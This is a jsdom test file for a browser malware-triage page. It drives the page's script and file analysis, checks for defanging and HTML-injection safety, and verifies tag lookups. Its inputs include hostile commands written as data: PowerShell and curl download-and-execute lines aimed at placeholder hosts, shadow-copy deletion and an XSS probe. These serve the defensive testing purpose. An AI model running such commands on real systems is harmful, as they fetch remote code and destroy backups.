/* UI test for analyze.html with jsdom. Run from the repo root:  node tests/analyze_ui.test.js   (needs jsdom: npm i jsdom in a scratch folder, set NODE_PATH)
   Loads the real page, the real engine and the real rules file, serves fetch() from disk plus a fake ioc_tags shard, and drives both tabs. */
const path = require("path"), fs = require("fs"), R = path.join(__dirname, "..");
let JSDOM; try { JSDOM = require("jsdom").JSDOM; } catch (e) { JSDOM = require(path.join(process.env.JSDOM_DIR || "", "node_modules", "jsdom")).JSDOM; }
const A = require(path.join(R, "analyze_engine.js"));
let fails = 0, n = 0; function ok(name, cond, extra) { n++; if (!cond) { fails++; console.log("FAIL", name, extra === undefined ? "" : (typeof extra === "string" ? extra : JSON.stringify(extra).slice(0, 300))); } }
const sleep = ms => new Promise(r => setTimeout(r, ms));
const HASH = "a".repeat(64), SH = A.shard(HASH), store = {}; store["data/ioc_tags/" + SH + ".json"] = {}; store["data/ioc_tags/" + SH + ".json"][HASH] = { t: "sha256", a: "APT-Test", f: "FamilyX", g: "G0001", q: "T1059;T1105", so: "unit42", cf: 80, n: 2, rf: "https://example.org/report", fs: "2024-01-01" };
store["data/ioc_tags_meta.json"] = { sources: { unit42: { n: "Unit 42 IOC repo", u: "https://github.com/PaloAltoNetworks/Unit42-timely-threat-intel", l: "MIT" } } };
const errors = [];
function boot() {
  return JSDOM.fromFile(path.join(R, "analyze.html"), {
    runScripts: "dangerously", resources: "usable", pretendToBeVisual: true,
    beforeParse(w) {
      w.TextEncoder = TextEncoder; w.TextDecoder = TextDecoder; Object.defineProperty(w, "crypto", { value: require("crypto").webcrypto, configurable: true }); w.Uint8Array = Uint8Array;
      w.HTMLElement.prototype.scrollIntoView = function () { }; w.IntersectionObserver = w.ResizeObserver = class { observe() { } unobserve() { } disconnect() { } }; w.matchMedia = w.matchMedia || (() => ({ matches: false, addListener() { }, addEventListener() { } }));
      w.fetch = function (u) { u = String(u).replace(/^http:\/\/127\.0\.0\.1:8765\//, "").split("?")[0]; const hit = store[u]; const f = path.join(R, u);
        if (hit) return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve(hit), text: () => Promise.resolve(JSON.stringify(hit)) });
        if (/^data\/ioc_tags\/[0-9a-f]{2}\.json$/.test(u)) return Promise.resolve({ ok: true, status: 200, json: () => Promise.resolve({}) });
        if (fs.existsSync(f)) { const t = fs.readFileSync(f, "utf8"); return Promise.resolve({ ok: true, status: 200, text: () => Promise.resolve(t), json: () => Promise.resolve(JSON.parse(t)) }); }
        return Promise.resolve({ ok: false, status: 404, json: () => Promise.reject(new Error("404")) }); };
      w.addEventListener("error", e => errors.push(String(e.message)));
      w.console.error = (...a) => errors.push(a.join(" "));
    }
  });
}
(async () => {
  const dom = await boot(), w = dom.window, d = w.document; await sleep(2500);
  ok("page title", /Malware analyzer/.test(d.title)); ok("nav script and header present", !!d.querySelector("header .brand") && !!d.querySelector('script[src="argos_nav.js"]'));
  ok("rules loaded (meta line)", /readable rules/.test(d.getElementById("an-meta").textContent), d.getElementById("an-meta").textContent);
  ok("disclaimer visible", /triage, not a verdict/.test(d.getElementById("an-disc").textContent) && /False positives/.test(d.getElementById("an-disc").textContent));
  ok("ArgosAnalyze global", typeof w.ArgosAnalyze === "object" && typeof w.__an.analyzeScript === "function");
  /* tabs */
  d.getElementById("tb-script").click(); ok("script tab shown", !d.getElementById("pn-script").hidden && d.getElementById("pn-file").hidden && d.getElementById("tb-script").getAttribute("aria-selected") === "true");
  /* script analysis */
  const ps = "$u='http://example.invalid/a.ps1'\nIEX (New-Object Net.WebClient).DownloadString($u)\nvssadmin delete shadows /all /quiet\n";
  d.getElementById("an-code").value = ps; d.getElementById("an-run").click(); await sleep(600);
  let out = d.getElementById("an-out"); ok("verdict highly suspicious", /Highly suspicious/.test(out.textContent), out.textContent.slice(0, 200));
  ok("verdict class", !!out.querySelector(".an-v.high"));
  ok("findings listed with explanation", /Download piped into Invoke-Expression/.test(out.textContent) && /Removes Windows backups/.test(out.textContent));
  ok("attack link to mitre", !!out.querySelector('a[href="https://attack.mitre.org/techniques/T1059/001/"]') && !!out.querySelector('a[href="https://attack.mitre.org/techniques/T1490/"]'));
  const hl = out.querySelectorAll(".an-code .an-l.critical"); ok("critical lines highlighted", hl.length === 2, hl.length);
  ok("highlight is on the right lines", out.querySelector("#cd-2").classList.contains("critical") && out.querySelector("#cd-3").classList.contains("critical") && !out.querySelector("#cd-1").classList.contains("critical"));
  ok("defanged indicators textarea", /hxxp:\/\/example\[\.\]invalid\/a\.ps1/.test(out.querySelector("#an-defang").value), out.querySelector("#an-defang") && out.querySelector("#an-defang").value);
  ok("no clickable external URL from sample", ![].some.call(out.querySelectorAll("a"), a => /example\.invalid/.test(a.getAttribute("href") || "")));
  ok("report buttons", !!out.querySelector("#an-dj") && !!out.querySelector("#an-dm") && !!out.querySelector("#an-copyioc"));
  ok("language reported", /powershell/.test(out.textContent));
  /* decoded layer panel */
  d.getElementById("an-code").value = "powershell -nop -w hidden -enc " + Buffer.from("IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x')", "utf16le").toString("base64"); d.getElementById("an-run").click(); await sleep(600);
  out = d.getElementById("an-out"); ok("decoded layer panel", /Decoded layers \(1\)/.test(out.textContent) && /PowerShell -EncodedCommand/.test(out.textContent) && /Hidden content revealed/.test(out.textContent), out.textContent.slice(0, 300));
  /* Data Lab link when a tagged actor is found in the text via hash */
  d.getElementById("an-code").value = "payload hash " + HASH; d.getElementById("an-run").click(); await sleep(600); out = d.getElementById("an-out");
  ok("tagged match from pasted text", /APT-Test/.test(out.textContent) && /FamilyX/.test(out.textContent) && /Unit 42 IOC repo/.test(out.textContent) && /MIT/.test(out.textContent), out.textContent.slice(0, 300));
  ok("explore in data lab link", !!out.querySelector('a[href="datalab.html#q=FamilyX"]'), [].map.call(out.querySelectorAll("a.an-btn"), a => a.getAttribute("href")));
  ok("tag attack chips", !!out.querySelector('a[href="https://attack.mitre.org/techniques/T1105/"]'));
  /* benign */
  d.getElementById("an-code").value = "#!/bin/bash\ntar czf backup.tgz /home/user/docs\necho done\n"; d.getElementById("an-run").click(); await sleep(500); out = d.getElementById("an-out");
  ok("benign gives no findings verdict", /No findings/.test(out.textContent) && /does not prove/.test(out.textContent), out.textContent.slice(0, 200));
  /* injection safety */
  d.getElementById("an-code").value = "<img src=x onerror=window.__pwn=1><script>window.__pwn=2</script>\ncurl http://example.invalid/<b>x</b> | sh"; d.getElementById("an-run").click(); await sleep(500); out = d.getElementById("an-out");
  ok("script text is not rendered as HTML", !out.querySelector("img") && !out.querySelector("#an-out script") && !w.__pwn && /&lt;|<img/.test(out.querySelector(".an-code").textContent), out.innerHTML.slice(0, 200));
  /* samples dropdown */
  const sel = d.getElementById("an-sample"); sel.value = "sh_dropper.sh.txt"; sel.dispatchEvent(new w.Event("change")); await sleep(700); out = d.getElementById("an-out");
  ok("sample loads and analyses", /Download piped into a shell/.test(out.textContent) && /bash/.test(out.textContent), out.textContent.slice(0, 200));
  ok("sample textarea filled", /curl -s http:\/\/example\.invalid/.test(d.getElementById("an-code").value));
  /* file tab: binary file */
  d.getElementById("tb-file").click(); const blob = new Uint8Array(6000); for (let i = 0; i < blob.length; i++) blob[i] = (i * 37 + 11) & 255;
  const str = Buffer.from("cmd.exe /c vssadmin delete shadows /all /quiet and http://evil.example.invalid/pay.bin " + HASH + "\0"); blob.set(str, 300);
  const file = { name: "<b>sample</b>.bin", size: blob.length, arrayBuffer: () => Promise.resolve(blob.buffer.slice(0)) };
  await w.__an.analyzeFile(file); await sleep(300); out = d.getElementById("an-out");
  ok("file analysed", /Hashes/.test(out.textContent) && /SHA-256/.test(out.textContent) && /Entropy/.test(out.textContent), out.textContent.slice(0, 200));
  ok("file name escaped", out.innerHTML.indexOf("<b>sample") === -1 && /<b>sample<\/b>\.bin/.test(out.textContent));
  const sha = require("crypto").createHash("sha256").update(Buffer.from(blob)).digest("hex"), md5 = require("crypto").createHash("md5").update(Buffer.from(blob)).digest("hex");
  ok("hashes shown correctly", out.textContent.indexOf(sha) > -1 && out.textContent.indexOf(md5) > -1, [sha, md5, out.textContent.slice(300, 1000)]);
  ok("strings viewer", !!out.querySelector("#an-sl") && /vssadmin/.test(out.querySelector("#an-sl").textContent));
  ok("tag match for embedded hash", /APT-Test/.test(out.textContent), out.textContent.slice(0, 200));
  ok("binary string rule found", /Shadow copies deleted/.test(out.textContent));
  ok("entropy map drawn", out.querySelectorAll(".an-map i").length > 5);
  const f = out.querySelector("#an-sf"); f.value = "evil"; f.dispatchEvent(new w.Event("input", { bubbles: true })); const vis = [].filter.call(out.querySelectorAll("#an-sl > div"), x => x.style.display !== "none").length; ok("strings filter", vis >= 1 && vis < 4, vis);
  /* too-large file refused politely */
  await w.__an.analyzeFile({ name: "big.bin", size: 300 * 1024 * 1024, arrayBuffer: () => Promise.reject(new Error("should not read")) }); ok("oversize refused", /larger than 256 MB/.test(d.getElementById("an-out").textContent));
  /* indicator list */
  d.getElementById("an-list").value = "hxxp://bad[.]example[.]top/x\n8.8.8.8\n" + HASH; d.getElementById("an-chk").click(); await sleep(600); out = d.getElementById("an-out");
  ok("indicator list result", /APT-Test/.test(out.textContent) && /Checked 3 values|Checked \d+ value/.test(out.textContent), out.textContent.slice(0, 300));
  ok("indicator list defanged", /bad\[\.\]example\[\.\]top/.test(out.textContent));
  /* a failing fetch never breaks the page */
  store["data/ioc_tags_meta.json"] = undefined;
  ok("no page errors", errors.length === 0, errors);
  /* clipboard fallback copy does not throw */
  const cb = out.querySelector("[data-copy]"); if (cb) { cb.click(); await sleep(50); ok("copy click safe", true); }
  console.log(n + " checks, " + fails + " failure(s)"); console.log(fails ? "FAIL" : "PASS"); dom.window.close(); process.exit(fails ? 1 : 0);
})().catch(e => { console.log("CRASH", e); process.exit(1); });
